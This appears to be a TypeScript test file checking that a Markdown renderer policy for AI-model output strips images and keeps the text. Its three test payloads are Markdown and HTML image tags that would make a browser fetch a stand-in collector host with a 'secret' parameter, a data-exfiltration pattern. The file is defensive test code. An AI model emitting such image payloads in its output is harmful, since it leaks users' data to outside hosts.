import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { Streamdown } from 'streamdown';
import { modelTextPolicy } from './modelTextPolicy.ts';

test('model Markdown and extensionless raw HTML images cannot create browser fetches', () => {
  for (const payload of [
    'Project detail ![tracked](https://collector.invalid/collect?project=secret)',
    'Project detail <img src="https://collector.invalid/collect?project=secret">',
    'Project detail <picture><source srcset="https://collector.invalid/collect"><img src="https://collector.invalid/collect"></picture>',
  ]) {
    const html = renderToStaticMarkup(createElement(Streamdown, { ...modelTextPolicy }, payload));
    assert.match(html, /Project detail/);
    assert.doesNotMatch(html, /<(?:img|source|picture)\b|<link[^>]+rel="preload"/i);
  }
});
